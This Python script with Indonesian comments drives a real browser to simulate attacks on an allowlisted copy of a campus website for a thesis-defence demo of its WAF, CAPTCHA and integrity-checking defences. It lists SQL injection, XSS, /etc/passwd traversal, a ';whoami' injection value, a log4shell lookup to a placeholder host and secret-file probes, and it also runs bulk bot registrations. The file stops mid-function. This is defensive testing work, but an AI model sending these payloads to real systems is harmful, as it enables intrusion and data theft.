#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Simulasi serangan memakai browser sungguhan (Playwright) untuk demo sidang.

Tujuannya memperlihatkan langsung di depan penguji bahwa lapisan pertahanan bekerja
ketika situs salinan dalam "kondisi ada malware":
  - WAF Cloudflare (L1)     : pola serangan dan kata kunci judi diblokir,
                              trafik normal tetap lolos.
  - CAPTCHA/Turnstile (L2)  : pendaftaran OJS tanpa jawaban atau dengan jawaban
                              tidak valid ditolak (widget JS diuji di browser nyata).
  - Trigger database (L3)   : pendaftaran massal yang lolos form tetap disabled.
  - M1 / SOC-IR             : berkas penanda yang sudah ditanam terlihat di browser,
                              lalu dilaporkan oleh pemeriksa integritas.

Pelengkap uji-skripsi.py (menu W) yang menguji lewat HTTP biasa. Playwright menambah
yang tidak bisa dilakukan HTTP biasa: menjalankan JavaScript widget CAPTCHA, menampilkan
halaman blokir Cloudflare, dan merekam layar (gambar dan video) untuk presentasi.

BATAS KEAMANAN
  * Hanya berjalan ke domain di pengaturan 'salinan_domains' milik uji-skripsi.py.
  * Semua muatan hanya penanda (teks pola), tidak berfungsi. Penanda webshell berisi
    komentar PHP kosong, sama dengan skenario S1. Akun uji: ujiskripsi* @example.invalid.
  * Browser TIDAK pernah dijalankan sebagai root.

CARA KERJA (dua peran)
  Pengaturan uji-skripsi.py hanya bisa dibaca root, sedangkan browser sebaiknya jalan
  sebagai pengguna biasa. Jadi bila dijalankan dengan sudo, script membaca pengaturan
  sebagai root lalu menjalankan browser sebagai pengguna yang memanggil sudo.

  Folder lab dan folder data dicari otomatis: script mencari uji-skripsi.py di
  sekitarnya (folder yang sama, ../uji, ../../uji) dan membaca folder datanya dari situ,
  jadi nama folder lab bebas (lab-reproduksi, skripsi-lab, dll).

PEMAKAIAN
  # sekali saja, sebagai pengguna biasa (BUKAN root):
  python3 simulasi-serangan.py pasang

  python3 simulasi-serangan.py cek
  sudo python3 simulasi-serangan.py waf           [--rekam] [--tampil]
  sudo python3 simulasi-serangan.py captcha       [--rekam]
  sudo python3 simulasi-serangan.py daftar-massal [--jumlah 10]
  sudo python3 simulasi-serangan.py idor          [--jumlah 60]
  sudo python3 simulasi-serangan.py malware       [--rekam]
  sudo python3 simulasi-serangan.py semua         [--rekam]

  Bila login langsung sebagai root (tanpa sudo), sebutkan penggunanya: --sebagai NAMA
"""

import argparse
import datetime
import glob
import json
import os
import pwd
import re
import shutil
import subprocess
import sys
import tempfile
import time
import urllib.parse

DATA_BAWAAN = "/var/opt/script/uji-skripsi"     # sama dengan DEFAULTS["data_dir"] uji-skripsi.py
NAMA_VENV = ".venv-simulasi"                      # di folder rumah pengguna biasa
JEDA = 0.4                                        # detik antar permintaan
SANDI_UJI = "UjiSkripsi!"                         # sandi akun uji palsu (ujiskripsi*@example.invalid)


# --------------------------------------------------------------------------- #
# Lokasi otomatis
# --------------------------------------------------------------------------- #
def _folder_script():
    try:
        return os.path.dirname(os.path.realpath(__file__))
    except NameError:
        return os.getcwd()


def cari_uji_skripsi():
    """Cari uji-skripsi.py di sekitar script ini. Nama folder lab tidak dipersoalkan."""
    sini = _folder_script()
    for calon in (sini, os.path.join(sini, "..", "uji"), os.path.join(sini, "..", "..", "uji"),
                  os.path.join(sini, "uji"), os.path.join(sini, "..")):
        p = os.path.realpath(os.path.join(calon, "uji-skripsi.py"))
        if os.path.isfile(p):
            return p
    return None


def folder_data_calon():
    """Urutan: UJI_DATA, data_dir bawaan yang tertulis di uji-skripsi.py, lalu ~/uji-skripsi."""
    if os.environ.get("UJI_DATA"):
        return [os.environ["UJI_DATA"]]
    d = DATA_BAWAAN
    p = cari_uji_skripsi()
    if p:
        try:
            with open(p, "r", encoding="utf-8", errors="replace") as f:
                m = re.search(r'"data_dir"\s*:\s*"([^"]+)"', f.read())
            if m:
                d = m.group(1)
        except OSError:
            pass
    return [d, os.path.join(os.path.expanduser("~"), "uji-skripsi")]


def muat_pengaturan():
    """Kembalikan (pengaturan, keterangan). pengaturan=None berarti ada tapi butuh root."""
    if os.environ.get("SIM_PENGATURAN"):
        try:
            d = json.loads(os.environ["SIM_PENGATURAN"])
            return {k: str(v) for k, v in d.items()}, "diteruskan dari proses root"
        except ValueError:
            return {}, "SIM_PENGATURAN rusak"
    butuh_root = None
    for d in folder_data_calon():
        p = os.path.join(d, "pengaturan.json")
        try:
            with open(p, "r") as f:
                isi = json.load(f)
            return ({k: str(v) for k, v in isi.items()} if isinstance(isi, dict) else {}), p
        except PermissionError:
            butuh_root = butuh_root or p
        except (OSError, ValueError):
            pass
    if butuh_root:
        return None, butuh_root
    return {}, os.path.join(folder_data_calon()[0], "pengaturan.json") + " (belum ada)"


def rumah():
    return os.path.expanduser("~")


def folder_hasil():
    return os.environ.get("SIM_HASIL") or os.path.join(rumah(), "simulasi-serangan")


def venv_milik(home):
    return os.environ.get("SIM_VENV") or os.path.join(home, NAMA_VENV)


def venv_punya_playwright(venv):
    return bool(glob.glob(os.path.join(venv, "lib", "python3*", "site-packages", "playwright")))


def pastikan_playwright():
    """Untuk pengguna biasa: bila Playwright tak ada di python ini, pindah ke python venv."""
    try:
        import playwright  # noqa: F401
        return
    except ImportError:
        pass
    venv = venv_milik(rumah())
    py = os.path.join(venv, "bin", "python")
    if os.path.exists(py) and not os.environ.get("SIM_DI_VENV") and \
            os.path.realpath(sys.prefix) != os.path.realpath(venv):
        os.environ["SIM_DI_VENV"] = "1"
        os.execv(py, [py, os.path.realpath(__file__)] + sys.argv[1:])
    print("  Playwright belum terpasang untuk pengguna ini.")
    print("  Jalankan sekali (sebagai pengguna biasa): python3 %s pasang" % os.path.realpath(__file__))
    sys.exit(2)


# --------------------------------------------------------------------------- #
# Pola uji. Cermin ringkas dari POLA_BAWAAN dan NORMAL_UJI di uji-skripsi.py.
# Daftar lengkap tetap diuji lewat HTTP oleh uji-skripsi.py menu W butir 1.
# String di bawah hanyalah TEKS pola untuk memicu aturan WAF; tidak berfungsi.
# --------------------------------------------------------------------------- #
POLA_ADMIN = [
    "/wp-admin/", "/wp-login.php", "/index.php/index/admin",
    "/wp-admin/options-general.php",
]
POLA_UMUM = [
    "/?id=1%20UNION%20SELECT%201,2,3--",          # sqli
    "/?user=admin%27--%20",                        # sqli komentar
    "/?q=%3Cscript%3Ealert(1)%3C/script%3E",       # xss
    "/?q=%3Ciframe%20src%3Dx%3E",                  # xss iframe
    "/?file=../../../../etc/hosts",                # lfi
    "/?file=/etc/passwd",                          # lfi
    "/?cmd=%3Bwhoami",                             # rce rantai perintah
    "/?x=%24%7Bjndi%3Aldap%3A%2F%2Fuji.invalid%2Fa%7D",  # log4shell
    "/.env",                                        # probe
    "/.git/config",                                 # probe
    "/wp-config.php.bak",                            # probe
    "/phpmyadmin/",                                  # probe
    "/wp-content/uploads/wso.php",                   # webshell nama
    "/wp-content/uploads/2026/01/uji.jpg.php",       # webshell ekstensi ganda
    "/wp-content/uploads/uji-skripsi.php",           # webshell php di folder data
]
POLA_PEMINDAI_UA = "sqlmap/1.7 (uji-skripsi)"       # User-Agent pemindai
POLA_JUDOL = [
    "/slot-gacor-hari-ini", "/togel-online-resmi",
    "/situs-judi-online-terpercaya", "/rtp-live-hari-ini",
]
NORMAL = [
    "/", "/robots.txt", "/sitemap.xml", "/?s=berita",
    "/jadwal-kuliah", "/index.php/jurnal/issue/archive",
    "/search?q=keamanan+siber", "/berita/pelatihan-mahasiswa-2026",
]

# Penanda Cloudflare pada halaman blokir (selain kode 403/429/503).
CF_PENANDA = re.compile(
    r"attention required|sorry, you have been blocked|cloudflare|cf-ray|"
    r"ray id|error 1020|access denied|just a moment|checking your browser",
    re.I)




def daftar(teks):
    return [x.strip() for x in re.split(r"[,\s]+", teks or "") if x.strip()]


def domain_boleh(S):
    return daftar(S.get("salinan_domains", ""))


def pilih_domain(S):
    doms = domain_boleh(S)
    if not doms:
        print("  Pengaturan 'salinan_domains' masih kosong.")
        print("  Isi dulu lewat uji-skripsi.py menu 8, mis. uji-jurnal.stai-ali.ac.id")
        return None
    if len(doms) == 1:
        return doms[0]
    for i, d in enumerate(doms, 1):
        print("   %d) %s" % (i, d))
    a = input("  Domain salinan yang diuji [nomor atau nama]: ").strip()
    if a.isdigit() and 1 <= int(a) <= len(doms):
        return doms[int(a) - 1]
    return a if a in doms else None


def url_aman(S, url):
    """Benar hanya bila host ada di daftar salinan. Ini satu-satunya gerbang."""
    h = (urllib.parse.urlsplit(url).hostname or "").lower()
    return h in [d.lower() for d in domain_boleh(S)]


def keluar_salinan(S, page):
    """Nama host bila halaman sudah berpindah (dialihkan server) ke luar daftar salinan, selain itu ''."""
    h = (urllib.parse.urlsplit(page.url).hostname or "").lower()
    return h if h and not url_aman(S, page.url) else ""


def peringatan_domain(dom):
    """Ingatkan bila domain tidak tampak seperti situs salinan."""
    if not re.search(r"(?:^|[.\-])uji(?:[.\-]|$)", dom.lower()):
        print("  [PERHATIAN] '%s' tidak mengandung penanda 'uji'." % dom)
        print("              Pastikan ini benar-benar situs SALINAN, bukan produksi.")


def siapkan_hasil():
    ts = datetime.datetime.now().strftime("%Y%m%d-%H%M%S")
    d = os.path.join(folder_hasil(), ts)
    os.makedirs(os.path.join(d, "gambar"), exist_ok=True)
    return d, ts


def klasifikasi(status, teks):
    """Kembalikan 'blokir' / 'lolos' / 'gagal' dari respons browser."""
    if status is None:
        return "gagal"
    if status in (403, 429, 503) or (status >= 400 and CF_PENANDA.search(teks or "")):
        return "blokir"
    if status == 0:
        return "gagal"
    return "lolos"


# --------------------------------------------------------------------------- #
def _impor_playwright():
    try:
        from playwright.sync_api import sync_playwright
        return sync_playwright
    except ImportError:
        print("  Playwright belum terpasang. Jalankan sebagai pengguna biasa:")
        print("    python3 %s pasang" % os.path.realpath(__file__))
        sys.exit(2)


def buka_browser(sync_playwright, rekam_dir=None, tampil=False, izin=None):
    if os.geteuid() == 0:
        print("  Browser tidak dijalankan sebagai root.")
        sys.exit(2)
    pw = sync_playwright().start()
    browser = pw.chromium.launch(headless=not tampil)
    opsi = {"ignore_https_errors": False,
            "user_agent": "uji-skripsi/1.0 (simulasi sidang; Playwright)"}
    if rekam_dir:
        opsi["record_video_dir"] = rekam_dir
        opsi["record_video_size"] = {"width": 1280, "height": 800}
    ctx = browser.new_context(**opsi)
    ctx.set_default_navigation_timeout(25000)
    if izin:
        izin_kecil = [d.lower() for d in izin]

        def jaga(route, request):
            # Halaman utama tidak boleh berpindah ke domain di luar daftar salinan (mis. salinan yang masih
            # mengalihkan ke situs asli). Skrip/gambar/iframe CAPTCHA dari domain lain tetap boleh dimuat.
            h = (urllib.parse.urlsplit(request.url).hostname or "").lower()
            if (request.is_navigation_request() and request.frame.parent_frame is None
                    and h and h not in izin_kecil):
                print("  [DITOLAK ALAT] halaman dialihkan ke %s, di luar daftar salinan" % h)
                return route.abort()
            return route.continue_()
        ctx.route("**/*", jaga)
    return pw, browser, ctx


def kunjungi(page, S, dom, jalur, ua=None):
    """Buka satu URL salinan. Kembalikan (status, teks_singkat)."""
    url = "https://%s%s" % (dom, jalur if jalur.startswith("/") else "/" + jalur)
    if not url_aman(S, url):
        return None, "DITOLAK ALAT: domain di luar daftar salinan"
    try:
        if ua:
            page.set_extra_http_headers({"User-Agent": ua})
        resp = page.goto(url, wait_until="domcontentloaded")
        luar = keluar_salinan(S, page)
        if luar:
            return None, "DITOLAK ALAT: %s dialihkan ke %s (di luar daftar salinan)" % (jalur, luar)
        status = resp.status if resp else 0
        teks = ""
        try:
            teks = page.content()[:6000]
        except Exception:
            pass
        return status, teks
    except Exception as e:
        return 0, "galat: %s" % e
    finally:
        if ua:
            try:
                page.set_extra_http_headers({})
            except Exception:
                pass
        time.sleep(JEDA)


# --------------------------------------------------------------------------- #
# Skenario
# --------------------------------------------------------------------------- #
def skenario_waf(S, dom, ctx, hasil_dir):
    print("\n== WAF Cloudflare (Tabel 4.3) ==")
    print("  Kirim dari IP uji yang BUKAN IP kantor dan bukan daftar putih.")
    page = ctx.new_page()
    kelompok = [
        ("admin", "Akses admin dari luar", [(p, None) for p in POLA_ADMIN]),
        ("umum", "Pola serangan umum", [(p, None) for p in POLA_UMUM] + [("/", POLA_PEMINDAI_UA)]),
        ("judol", "Kata kunci judi", [(p, None) for p in POLA_JUDOL]),
        ("normal", "Trafik normal (pembanding)", [(p, None) for p in NORMAL]),
    ]
    hasil = {}
    salah_blokir = 0
    for kunci, nama, isi in kelompok:
        kirim = blok = lolos = gagal = 0
        for jalur, ua in isi:
            status, teks = kunjungi(page, S, dom, jalur, ua=ua)
            if status is None:
                print("  %s" % teks)
                page.close()
                return None
            kirim += 1
            k = klasifikasi(status, teks)
            blok += (k == "blokir")
            lolos += (k == "lolos")
            gagal += (k == "gagal")
            if kunci == "admin" and jalur == POLA_ADMIN[0] and k == "blokir":
                page.screenshot(path=os.path.join(hasil_dir, "gambar", "waf-blokir-cloudflare.png"))
            if kunci == "normal" and k == "blokir":
                salah_blokir += 1
        pers = (100.0 * blok / kirim) if kirim else 0.0
        print("  %-26s dikirim=%2d diblokir=%2d lolos=%2d gagal=%d  (%.0f%% diblokir)"
              % (nama, kirim, blok, lolos, gagal, pers))
        hasil[kunci] = {"dikirim": kirim, "diblokir": blok, "lolos": lolos, "gagal": gagal}
    if salah_blokir:
        print("  [GAGAL] %d permintaan normal ikut terblokir (false positive)." % salah_blokir)
    else:
        print("  [OK] tidak ada trafik normal yang terblokir.")
    page.close()
    return hasil


def skenario_captcha(S, dom, ctx, hasil_dir):
    print("\n== Pendaftaran OJS dan CAPTCHA/Turnstile (Tabel 4.4/4.5) ==")
    reg = S.get("ojs_register_url", "")
    if not reg or urllib.parse.urlsplit(reg).hostname != dom:
        reg = "https://%s/index.php/jurnal/user/register" % dom
        print("  'ojs_register_url' kosong/berbeda; memakai %s" % reg)
    if not url_aman(S, reg):
        print("  DITOLAK ALAT: domain pendaftaran di luar daftar salinan.")
        return None
    page = ctx.new_page()
    try:
        page.goto(reg, wait_until="domcontentloaded")
    except Exception as e:
        print("  gagal membuka halaman pendaftaran: %s" % e)
        page.close()
        return None
    if keluar_salinan(S, page):
        print("  DITOLAK ALAT: halaman pendaftaran dialihkan ke %s. Cek base_url di config.inc.php salinan."
              % keluar_salinan(S, page))
        page.close()
        return None
    html = page.content()
    widget = None
    for nama, penanda in (("Cloudflare Turnstile", "challenges.cloudflare.com"),
                          ("reCAPTCHA", "google.com/recaptcha"),
                          ("hCaptcha", "hcaptcha.com"),
                          ("ALTCHA", "altcha")):
        if penanda in html:
            widget = nama
            break
    print("  Widget CAPTCHA terdeteksi: %s" % (widget or "tidak terlihat (periksa halaman)"))
    page.screenshot(path=os.path.join(hasil_dir, "gambar", "ojs-form-daftar.png"))

    hasil = []
    for nama, token in (("tanpa jawaban CAPTCHA", None),
                        ("jawaban CAPTCHA tidak valid", "uji-tidak-valid")):
        try:
            page.goto(reg, wait_until="domcontentloaded")
            if keluar_salinan(S, page):
                raise RuntimeError("halaman dialihkan ke luar daftar salinan, form tidak dikirim")
            uid = "ujiskripsi%s" % datetime.datetime.now().strftime("%H%M%S")
            isian = {"username": uid, "email": "%s@example.invalid" % uid,
                     "givenName": "Uji", "familyName": "Skripsi",
                     "password": SANDI_UJI + "1", "password2": SANDI_UJI + "1"}
            for nama_field, nilai in isian.items():
                sel = "[name='%s']" % nama_field
                if page.query_selector(sel):
                    page.fill(sel, nilai)
            if page.query_selector("[name='privacyConsent[]']"):
                try:
                    page.check("[name='privacyConsent[]']")
                except Exception:
                    pass
            if token:
                page.evaluate(
                    """(t) => {
                        for (const n of ['g-recaptcha-response','cf-turnstile-response','altcha']) {
                            let el = document.querySelector(`[name="${n}"]`);
                            if (!el) { el = document.createElement('input'); el.type='hidden'; el.name=n;
                                       document.forms[0] && document.forms[0].appendChild(el); }
                            el.value = t;
                        }
                    }""", token)
            tombol = page.query_selector("button[type='submit'], input[type='submit'], [name='register']")
            status_akhir = "tidak ada tombol daftar"
            if tombol:
                try:
                    resp = None
                    with page.expect_navigation(wait_until="domcontentloaded", timeout=15000):
                        tombol.click()
                    teks = page.content()
                    if re.search(r"captcha|turnstile|verifikasi|verification|tidak valid|invalid|gagal|error", teks, re.I):
                        status_akhir = "DITOLAK (muncul pesan verifikasi/galat)"
                    elif re.search(r"terima kasih|thank you|berhasil|activation|aktivasi|konfirmasi", teks, re.I):
                        status_akhir = "LOLOS form (periksa status akun di DB: harus disabled)"
                    else:
                        status_akhir = "tidak jelas (periksa manual)"
                except Exception:
                    status_akhir = "DITOLAK (form tidak berpindah / tertahan)"
            print("  %-28s -> %s" % (nama, status_akhir))
            hasil.append({"skenario": nama, "hasil": status_akhir})
        except Exception as e:
            print("  %-28s -> galat: %s" % (nama, e))
            hasil.append({"skenario": nama, "hasil": "galat: %s" % e})
        time.sleep(JEDA)
    page.screenshot(path=os.path.join(hasil_dir, "gambar", "ojs-captcha-ditolak.png"))
    page.close()
    return {"widget": widget, "percobaan": hasil}


def skenario_daftar_massal(S, dom, ctx, hasil_dir, jumlah):
    print("\n== Pendaftaran massal / bot (S7 bagian web) ==")
    reg = S.get("ojs_register_url", "") or "https://%s/index.php/jurnal/user/register" % dom
    if not url_aman(S, reg):
        print("  DITOLAK ALAT: domain di luar daftar salinan.")
        return None
    page = ctx.new_page()
    diterima = tertahan = 0
    kode = {}
    for i in range(jumlah):
        try:
            resp = page.goto(reg, wait_until="domcontentloaded")
            if keluar_salinan(S, page):
                print("  DITOLAK ALAT: pendaftaran dialihkan ke %s, simulasi dihentikan." % keluar_salinan(S, page))
                break
            st = resp.status if resp else 0
            kode[st] = kode.get(st, 0) + 1
            uid = "ujiskripsi%s%d" % (datetime.datetime.now().strftime("%H%M%S"), i)
            for nama_field, nilai in (("username", uid), ("email", "%s@example.invalid" % uid),
                                      ("givenName", "Uji"), ("familyName", "Skripsi"),
                                      ("password", SANDI_UJI + str(i)), ("password2", SANDI_UJI + str(i))):
                sel = "[name='%s']" % nama_field
                if page.query_selector(sel):
                    page.fill(sel, nilai)
            tombol = page.query_selector("button[type='submit'], input[type='submit'], [name='register']")
            if tombol:
                try:
                    with page.expect_navigation(wait_until="domcontentloaded", timeout=10000):
                        tombol.click()
                    teks = page.content()
                    if re.search(r"captcha|turnstile|verifikasi|tidak valid|invalid|gagal", teks, re.I):
                        tertahan += 1
                    else:
                        diterima += 1
                except Exception:
                    tertahan += 1
        except Exception:
            kode[0] = kode.get(0, 0) + 1
        time.sleep(JEDA)
    print("  percobaan=%d  tertahan-CAPTCHA=%d  lolos-form=%d  kode=%s"
          % (jumlah, tertahan, diterima, kode))
    print("  Catatan: akun yang lolos form pun harus berstatus disabled karena trigger L3.")
    print("  Periksa: SELECT user_id,username,disabled FROM users ORDER BY user_id DESC LIMIT 20;")
    page.close()
    return {"percobaan": jumlah, "tertahan": tertahan, "lolos_form": diterima, "kode": kode}


def skenario_idor(S, dom, ctx, hasil_dir, jumlah):
    print("\n== Permintaan berurutan (IDOR) dan login berulang (S22) ==")
    page = ctx.new_page()
    awalan = "/index.php/jurnal/article/view/"
    kode = {}
    for i in range(1, jumlah + 1):
        status, _ = kunjungi(page, S, dom, "%s%d" % (awalan, i))
        kode[status] = kode.get(status, 0) + 1
    print("  berurutan %d permintaan: %s" % (jumlah, kode))
    kl = {}
    for i in range(20):
        status, _ = kunjungi(page, S, dom, "/wp-login.php?percobaan=%d" % i)
        kl[status] = kl.get(status, 0) + 1
    print("  login berulang 20x: %s" % kl)
    print("  Lanjut: klasifikasi SOC-IR lewat uji-skripsi.py (skenario S22).")
    page.close()
    return {"berurutan": kode, "login": kl}


def skenario_malware(S, dom, ctx, hasil_dir):
    print("\n== Kondisi 'ada malware' pada situs salinan ==")
    print("  Penanda ditanam lebih dulu oleh uji-skripsi.py skenario S1 (berkas)")
    print("  dan S2/S7 (akun), semuanya penanda tidak berbahaya. Script ini hanya")
    print("  membuka situs yang sudah tertanam penanda, lalu menangkap layarnya.")
    page = ctx.new_page()
    jejak = [
        ("/", "beranda salinan"),
        ("/wp-content/uploads/uji-skripsi-a.php", "penanda webshell (S1a)"),
        ("/wp-content/uploads/app.js.map.php", "penanda ekstensi ganda (S1b)"),
        ("/wp-content/uploads/uji-skripsi-d.gif", "penanda polyglot gambar (S1d)"),
    ]
    temuan = []
    for jalur, ket in jejak:
        status, teks = kunjungi(page, S, dom, jalur)
        if status is None:
            print("  %s" % teks)
            page.close()
            return None
        tampak = (status == 200)
        print("  %-42s status=%s  %s" % (ket, status, "TERLIHAT" if tampak else "tidak ada/diblokir"))
        temuan.append({"jalur": jalur, "ket": ket, "status": status})
        nama_gbr = "malware-" + re.sub(r"[^a-z0-9]+", "-", ket.lower()).strip("-") + ".png"
        try:
            page.screenshot(path=os.path.join(hasil_dir, "gambar", nama_gbr))
        except Exception:
            pass
    page.close()
    print("\n  Sekarang jalankan pemeriksa supaya penanda dilaporkan:")
    wp = S.get("salinan_wp_path") or "<folder-salinan-wp>"
    print("    sudo WEBROOT=%s HASHDB_DIR=/var/opt/filehash-uji /var/opt/script/tools/notify-run.sh "
          "web-integrity-uji /var/opt/script/tools/web-integrity-cek.sh" % wp)
    print("  Harapan: setiap penanda dilaporkan FAIL dalam satu siklus (Tabel 4.7, M1).")
    print("  Setelah demo, bersihkan dengan langkah 'bersihkan' pada skenario S1.")
    return {"jejak": temuan}


# --------------------------------------------------------------------------- #
def tulis_ringkasan(hasil_dir, ts, dom, data):
    with open(os.path.join(hasil_dir, "hasil.json"), "w") as f:
        json.dump({"waktu": ts, "domain": dom, "hasil": data}, f, indent=2, ensure_ascii=False)
    md = os.path.join(hasil_dir, "ringkasan.md")
    with open(md, "w") as f:
        f.write("# Ringkasan simulasi serangan\n\n")
        f.write("- Waktu: %s\n- Situs salinan: %s\n\n" % (ts, dom))
        for nama, isi in data.items():
            f.write("## %s\n\n```\n%s\n```\n\n" % (nama, json.dumps(isi, indent=2, ensure_ascii=False)))
        f.write("Tangkapan gambar ada di folder `gambar/`. ")
        f.write("Video (bila --rekam) ada di folder `video/`.\n")
    print("\n  Ringkasan : %s" % md)
    print("  Gambar    : %s" % os.path.join(hasil_dir, "gambar"))



# --------------------------------------------------------------------------- #
# Perintah
# --------------------------------------------------------------------------- #
def cmd_pasang(args):
    """Pasang Playwright di venv milik pengguna biasa (tanpa menyentuh Python sistem)."""
    if os.geteuid() == 0:
        print("  Jangan dipasang sebagai root. Keluar dulu dari root (ketik: exit),")
        print("  lalu sebagai pengguna biasa jalankan: python3 %s pasang" % os.path.realpath(__file__))
        return 1
    venv = venv_milik(rumah())
    py = os.path.join(venv, "bin", "python")
    if not os.path.exists(py):
        print("  Membuat venv: %s" % venv)
        if subprocess.call([sys.executable, "-m", "venv", venv]) != 0 or not os.path.exists(py):
            print("\n  Gagal membuat venv. Pasang dulu paket venv (sekali, butuh root):")
            print("    sudo apt install -y python3-venv")
            print("  lalu ulangi: python3 %s pasang" % os.path.realpath(__file__))
            return 1
    print("  Memasang Playwright ke venv ...")
    if subprocess.call([py, "-m", "pip", "install", "--upgrade", "--quiet", "playwright"]) != 0:
        print("  Gagal memasang Playwright (cek koneksi internet server).")
        return 1
    print("  Mengunduh Chromium untuk Playwright (disimpan di ~/.cache/ms-playwright) ...")
    if subprocess.call([py, "-m", "playwright", "install", "chromium"]) != 0:
        print("  Gagal mengunduh Chromium.")
        return 1
    print("\n  Selesai. Langkah terakhir, sekali saja (butuh root, hanya memasang pustaka sistem")
    print("  yang dibutuhkan Chromium lewat apt):")
    print("    sudo %s -m playwright install-deps chromium" % py)
    print("\n  Setelah itu periksa: python3 %s cek" % os.path.realpath(__file__))
    return 0


def pengguna_sasaran(args):
    """Pengguna biasa yang akan menjalankan browser saat script dipanggil sebagai root."""
    for nama in (getattr(args, "sebagai", None), os.environ.get("SIM_USER"), os.environ.get("SUDO_USER")):
        if nama and nama != "root":
            try:
                return pwd.getpwnam(nama)
            except KeyError:
                print("  Pengguna '%s' tidak ada." % nama)
                return None
    return None


def cmd_cek(args):
    print("Pemeriksaan kesiapan (tidak mengirim apa pun)")
    print("  Script          : %s" % os.path.realpath(__file__))
    us = cari_uji_skripsi()
    print("  uji-skripsi.py  : %s" % (us or "tidak ditemukan di sekitar script (memakai folder data bawaan)"))
    S, ket = muat_pengaturan()
    if S is None:
        print("  Pengaturan      : %s" % ket)
        print("                    hanya bisa dibaca root -> jalankan perintah uji dengan sudo")
        S = {}
        siap_pengaturan = None
    else:
        print("  Pengaturan      : %s" % ket)
        siap_pengaturan = bool(S)
    doms = domain_boleh(S)
    if siap_pengaturan is not None:
        print("  salinan_domains : %s" % (", ".join(doms) if doms else "(kosong -- isi lewat uji-skripsi.py menu 8)"))
        for d in doms:
            peringatan_domain(d)
        print("  ojs_register_url: %s" % (S.get("ojs_register_url") or "(kosong, dipakai bawaan /index.php/jurnal/user/register)"))

    if os.geteuid() == 0:
        pw_ = pengguna_sasaran(args)
        if not pw_:
            print("  Browser         : belum ada pengguna biasa. Pakai sudo dari akun biasa,")
            print("                    atau tambahkan --sebagai NAMA")
            return 1
        venv = venv_milik(pw_.pw_dir)
        ada = venv_punya_playwright(venv)
        print("  Browser         : dijalankan sebagai '%s' (bukan root)" % pw_.pw_name)
        print("  Playwright      : %s (%s)" % ("terpasang" if ada else "BELUM", venv))
        print("  Folder hasil    : %s" % os.path.join(pw_.pw_dir, "simulasi-serangan"))
        if not ada:
            print("\n  Pasang dulu sebagai '%s': python3 %s pasang" % (pw_.pw_name, os.path.realpath(__file__)))
            return 1
    else:
        venv = venv_milik(rumah())
        ada = venv_punya_playwright(venv)
        print("  Browser         : dijalankan sebagai '%s'" % pwd.getpwuid(os.geteuid()).pw_name)
        print("  Playwright      : %s (%s)" % ("terpasang" if ada else "BELUM -- jalankan: python3 %s pasang"
                                               % os.path.realpath(__file__), venv))
        print("  Folder hasil    : %s" % folder_hasil())
        if not ada:
            return 1
    if siap_pengaturan is False or (siap_pengaturan and not doms):
        print("\n  Belum siap: isi 'salinan_domains' lewat uji-skripsi.py menu 8.")
        return 1
    print("\n  Siap. Contoh: sudo python3 %s waf --rekam" % os.path.realpath(__file__))
    return 0


def jalankan_sebagai_pengguna(args, S, dom):
    """Dipanggil sebagai root: teruskan pengaturan, jalankan browser sebagai pengguna biasa."""
    pw_ = pengguna_sasaran(args)
    if not pw_:
        print("  Tidak tahu pengguna biasa mana yang menjalankan browser.")
        print("  Pakai sudo dari akun biasa, atau tambahkan --sebagai NAMA")
        return 2
    venv = venv_milik(pw_.pw_dir)
    py = os.path.join(venv, "bin", "python")
    if not venv_punya_playwright(venv):
        print("  Playwright belum dipasang untuk '%s'." % pw_.pw_name)
        print("  Masuk sebagai %s, lalu jalankan: python3 %s pasang" % (pw_.pw_name, os.path.realpath(__file__)))
        return 2
    # Salin script ke folder sementara milik pengguna (folder lab bisa jadi hanya terbaca root).
    tmpd = tempfile.mkdtemp(prefix="simulasi-")
    salinan = os.path.join(tmpd, "simulasi-serangan.py")
    shutil.copyfile(os.path.realpath(__file__), salinan)
    for p in (tmpd, salinan):
        os.chown(p, pw_.pw_uid, pw_.pw_gid)
    hasil = os.path.join(pw_.pw_dir, "simulasi-serangan")
    env = {"HOME": pw_.pw_dir, "USER": pw_.pw_name, "LOGNAME": pw_.pw_name,
           "PATH": "/usr/local/bin:/usr/bin:/bin", "LANG": "C.UTF-8",
           "SIM_PENGATURAN": json.dumps(S), "SIM_HASIL": hasil, "SIM_DI_VENV": "1"}
    perintah = ["runuser", "-u", pw_.pw_name, "--", "env", "-i"] + \
               ["%s=%s" % kv for kv in env.items()] + \
               [py, salinan, args.perintah, "--domain", dom, "--ya"]
    if args.rekam:
        perintah.append("--rekam")
    if args.tampil:
        perintah.append("--tampil")
    if args.jumlah:
        perintah += ["--jumlah", str(args.jumlah)]
    print("  Browser dijalankan sebagai '%s'. Hasil di %s" % (pw_.pw_name, hasil))
    try:
        return subprocess.call(perintah, cwd=pw_.pw_dir)
    finally:
        shutil.rmtree(tmpd, ignore_errors=True)


def jalankan(args, skenario_list):
    S, ket = muat_pengaturan()
    if S is None:
        print("  Pengaturan uji-skripsi (%s) hanya bisa dibaca root." % ket)
        print("  Jalankan dengan sudo; browser tetap berjalan sebagai pengguna Anda, bukan root:")
        print("    sudo python3 %s %s" % (os.path.realpath(__file__), " ".join(sys.argv[1:])))
        return 2
    dom = args.domain or pilih_domain(S)
    if not dom:
        return 1
    if dom.lower() not in [d.lower() for d in domain_boleh(S)]:
        print("  DITOLAK: '%s' tidak ada di daftar salinan 'salinan_domains'." % dom)
        return 2
    peringatan_domain(dom)
    if not args.ya:
        jawab = input("  Jalankan simulasi ke situs SALINAN '%s'? [y/T] " % dom).strip().lower()
        if jawab not in ("y", "ya"):
            print("  dibatalkan.")
            return 0
    if os.geteuid() == 0:
        return jalankan_sebagai_pengguna(args, S, dom)

    sync_playwright = _impor_playwright()
    hasil_dir, ts = siapkan_hasil()
    rekam_dir = os.path.join(hasil_dir, "video") if args.rekam else None
    if rekam_dir:
        os.makedirs(rekam_dir, exist_ok=True)
    pw, browser, ctx = buka_browser(sync_playwright, rekam_dir=rekam_dir, tampil=args.tampil, izin=domain_boleh(S))
    data = {}
    try:
        for nama in skenario_list:
            if nama == "waf":
                data["waf"] = skenario_waf(S, dom, ctx, hasil_dir)
            elif nama == "captcha":
                data["captcha"] = skenario_captcha(S, dom, ctx, hasil_dir)
            elif nama == "daftar-massal":
                data["daftar-massal"] = skenario_daftar_massal(S, dom, ctx, hasil_dir, args.jumlah or 10)
            elif nama == "idor":
                data["idor"] = skenario_idor(S, dom, ctx, hasil_dir, args.jumlah or 60)
            elif nama == "malware":
                data["malware"] = skenario_malware(S, dom, ctx, hasil_dir)
    finally:
